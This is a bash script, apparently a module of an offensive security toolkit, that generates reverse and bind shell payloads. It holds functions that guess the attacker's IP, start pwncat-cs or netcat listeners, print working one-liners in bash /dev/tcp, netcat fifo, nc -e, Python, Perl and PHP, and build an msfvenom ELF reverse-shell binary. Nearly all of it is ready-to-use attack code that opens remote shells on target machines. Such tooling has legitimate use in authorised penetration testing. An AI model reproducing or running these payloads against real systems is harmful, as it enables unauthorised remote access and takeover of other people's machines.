#!/usr/bin/env bash
# Reverse/bind shell payload generators and listener helpers (gated modules only).

lhost_guess() {
  local ip
  ip=$(ip -4 addr show tun0 2>/dev/null | grep -oE 'inet [0-9.]+' | awk '{print $2}' | head -1)
  [ -n "$ip" ] || ip=$(ip route get 1.1.1.1 2>/dev/null | grep -oE 'src [0-9.]+' | awk '{print $2}' | head -1)
  [ -n "$ip" ] || ip=$(hostname -I 2>/dev/null | awk '{print $1}')
  printf '%s' "${ip:-127.0.0.1}"
}

start_listener() {
  local port="$1"
  local log="$2"
  if [ "$port" -lt 1024 ] 2>/dev/null && [ "$(id -u)" != 0 ]; then
    printf '[!] listener port %s is privileged (needs root or a higher --lport)\n' "$port" >&2
  fi
  if command -v pwncat-cs >/dev/null 2>&1; then
    setsid pwncat-cs -l "$port" >"$log" 2>&1 </dev/null &
    echo $!
  elif command -v nc >/dev/null 2>&1; then
    setsid sh -c "nc -lvnp $port" >"$log" 2>&1 </dev/null &
    echo $!
  else
    return 1
  fi
}

revshell_cmds() {
  local h="$1"
  local p="$2"
  printf 'bash\tbash -c "bash -i >& /dev/tcp/%s/%s 0>&1"\n' "$h" "$p"
  printf 'bash-fd\tbash -c "0<&196;exec 196<>/dev/tcp/%s/%s; sh <&196 >&196 2>&196"\n' "$h" "$p"
  printf 'fifo\trm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc %s %s >/tmp/f\n' "$h" "$p"
  printf 'nc-e\tnc %s %s -e /bin/sh\n' "$h" "$p"
  printf 'python3\tpython3 -c '\''import socket,subprocess,os;s=socket.socket();s.connect(("%s",%s));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/sh","-i"])'\''\n' "$h" "$p"
  printf 'perl\tperl -e '\''use Socket;$i="%s";$p=%s;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));connect(S,sockaddr_in($p,inet_aton($i)));open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");'\''\n' "$h" "$p"
  printf 'php\tphp -r '\''$s=fsockopen("%s",%s);exec("/bin/sh -i <&3 >&3 2>&3");'\''\n' "$h" "$p"
}

bindshell_cmds() {
  local p="$1"
  printf 'nc-e\tnc -lvnp %s -e /bin/sh\n' "$p"
  printf 'nc-fifo\trm -f /tmp/.b;mkfifo /tmp/.b;cat /tmp/.b|/bin/sh -i 2>&1|nc -lvnp %s >/tmp/.b\n' "$p"
  printf 'ncbsd\trm -f /tmp/.b;mkfifo /tmp/.b;cat /tmp/.b|/bin/sh -i 2>&1|nc -l %s >/tmp/.b\n' "$p"
  printf 'python3\tpython3 -c '\''import socket,subprocess,os;s=socket.socket();s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",%s));s.listen(1);c,a=s.accept();[os.dup2(c.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/sh","-i"])'\''\n' "$p"
}

msfvenom_elf() {
  command -v msfvenom >/dev/null 2>&1 || return 1
  msfvenom -p linux/x64/shell_reverse_tcp LHOST="$1" LPORT="$2" -f elf -o "$3" >/dev/null 2>&1
}
